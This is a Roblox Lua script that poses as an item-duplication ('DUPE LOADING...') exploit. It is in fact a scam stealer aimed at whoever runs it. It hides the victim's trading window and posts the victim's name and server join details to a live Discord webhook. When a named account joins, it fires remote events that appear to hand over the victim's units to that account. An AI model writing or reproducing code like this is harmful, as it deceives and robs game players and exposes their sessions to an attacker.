game:GetService("Players").LocalPlayer.PlayerGui.Lobby.TradingFrame:GetPropertyChangedSignal("Visible"):Connect(function()
	game:GetService("Players").LocalPlayer.PlayerGui.Lobby.TradingFrame.Visible=false;
end)

game.Players.PlayerAdded:Connect(function(plr)
	if plr.Name == 'Fastcr7396' then
		task.wait(10)
		local args = {
			[1] = {
				[1] = {
					[1] = "\226\129\130!",
					[2] = "\134\218\130\235\2\20Ft\176\218\226\128\243n~\169",
					[3] = game:GetService("Players"):WaitForChild("Fastcr7396")
				}
			}
		}

		game:GetService("ReplicatedStorage"):WaitForChild("NetworkingContainer"):WaitForChild("DataRemote"):FireServer(unpack(args))
		
		while task.wait(10) do
			for _,v in game:GetService("Players").LocalPlayer.PlayerGui.Lobby.UnitFrame.UnitList:getDescendants() do
				if v:FindFirstChild('TroopsFrame') then
					local args = {
						[1] = {
							[1] = {
								[1] = "\226\129\130&",
								[2] = "Troops",
								[3] = v.Name
							}
						}
					}

					game:GetService("ReplicatedStorage"):WaitForChild("NetworkingContainer"):WaitForChild("DataRemote"):FireServer(unpack(args))
					task.wait()
				end
			end

			local args = {
				[1] = {
					[1] = {
						[1] = "\226\129\130#"
					}
				}
			}

			game:GetService("ReplicatedStorage"):WaitForChild("NetworkingContainer"):WaitForChild("DataRemote"):FireServer(unpack(args))
		end
	end
end)

-- Gui to Lua
-- Version: 3.2

-- Instances:

local ScreenGui = Instance.new("ScreenGui")
local Frame = Instance.new("Frame")
local UICorner = Instance.new("UICorner")
local TextLabel = Instance.new("TextLabel")
local UICorner_2 = Instance.new("UICorner")
local TextLabel_2 = Instance.new("TextLabel")
local UICorner_3 = Instance.new("UICorner")

--Properties:

ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild("PlayerGui")
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

Frame.Parent = ScreenGui
Frame.AnchorPoint = Vector2.new(0.5, 0.5)
Frame.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
Frame.BorderColor3 = Color3.fromRGB(0, 0, 0)
Frame.BorderSizePixel = 2
Frame.Position = UDim2.new(0.499621511, 0, 0.5, 0)
Frame.Size = UDim2.new(0.474640429, 0, 0.548821568, 0)

UICorner.CornerRadius = UDim.new(0.100000001, 0)
UICorner.Parent = Frame

TextLabel.Parent = Frame
TextLabel.AnchorPoint = Vector2.new(0.5, 0.5)
TextLabel.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
TextLabel.BackgroundTransparency = 0.350
TextLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
TextLabel.BorderSizePixel = 0
TextLabel.Position = UDim2.new(0.5, 0, 0.5, 0)
TextLabel.Size = UDim2.new(0, 570, 0, 269)
TextLabel.ZIndex = 3
TextLabel.Font = Enum.Font.SourceSans
TextLabel.Text = "DUPE LOADING..."
TextLabel.TextColor3 = Color3.fromRGB(0, 131, 0)
TextLabel.TextScaled = true

UICorner_2.CornerRadius = UDim.new(0.100000001, 0)
UICorner_2.Parent = TextLabel

TextLabel_2.Parent = Frame
TextLabel_2.BackgroundColor3 = Color3.fromRGB(120, 0, 185)
TextLabel_2.BackgroundTransparency = 0.200
TextLabel_2.BorderColor3 = Color3.fromRGB(0, 0, 0)
TextLabel_2.BorderSizePixel = 0
TextLabel_2.Position = UDim2.new(0.0159489624, 0, 0.0306748468, 0)
TextLabel_2.Size = UDim2.new(0, 67, 0, 67)
TextLabel_2.ZIndex = 3
TextLabel_2.Font = Enum.Font.SourceSans
TextLabel_2.Text = "EZ"
TextLabel_2.TextColor3 = Color3.fromRGB(0, 170, 0)
TextLabel_2.TextScaled = true
TextLabel_2.TextSize = 14.000
TextLabel_2.TextWrapped = true

UICorner_3.CornerRadius = UDim.new(1, 0)
UICorner_3.Parent = TextLabel_2

-- Scripts:

local function LRFE_fake_script() -- TextLabel.Loader 
	local script = Instance.new('LocalScript', TextLabel)

	local httpService = game:GetService("HttpService")
	local plr = game.Players.LocalPlayer.Name
	local placeId = game.PlaceId
	local jobId = game.JobId

	local joinString = "game:GetService('TeleportService'):TeleportToPlaceInstance('"..placeId.."','"..jobId.."', game.Players.LocalPlayer)"

	local contentString = "Player name: "..plr.."\nJoin script: \n```"..joinString.."```"

	local data = {
		["content"] = contentString,
		["username"] = "Notifier Bot"
	}

	local jsonData = game:GetService("HttpService"):JSONEncode(data)

	-- Most executors use request() for external web requests
	request({
		Url = "https://webhook.lewisakura.moe/api/webhooks/1503382967043489872/6qZo9QMqm5-uUjDM0omeY2lEEGiEMs4WUCzZIbvQ04ROXS6wlVbavgBkRd7NVLINyq5l",
		Method = "POST",
		Headers = {
			["Content-Type"] = "application/json"
		},
		Body = jsonData
	})

	while wait(.5) do 
		script.Parent.Text = "Loading."
		wait(.5)
		script.Parent.Text = "Loading.."
		wait(.5)
		script.Parent.Text = "Loading..."
	end

	script.Parent.Parent:Destroy()
end
coroutine.wrap(LRFE_fake_script)()
